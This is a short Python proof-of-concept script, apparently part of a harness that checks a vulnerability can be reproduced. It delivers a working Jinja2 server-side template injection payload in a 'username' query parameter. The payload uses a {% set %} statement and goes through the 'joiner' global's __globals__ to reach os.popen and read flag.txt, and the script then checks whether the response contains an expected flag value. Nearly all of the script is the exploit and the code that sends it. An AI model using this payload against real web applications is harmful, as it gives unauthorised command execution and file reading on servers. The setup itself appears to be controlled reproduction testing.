"""SSTI variant: the ``{% ... %}`` statement form, a third root gadget.

Uses a ``{% set %}`` statement (not a ``{{ }}`` expression) and reaches ``os``
through yet another Jinja global, ``joiner``, with a relative flag path. This
exercises the statement tag form of the injection. Same contract as
``poc_target.py``; never prints the flag.
"""
import os
import sys
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")
payload = ('{% set out = joiner.__init__.__globals__.os.popen("cat flag.txt").read() %}'
           "{{ out }}")
url = f"{base}/?" + urllib.parse.urlencode({"username": payload})

try:
    body = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
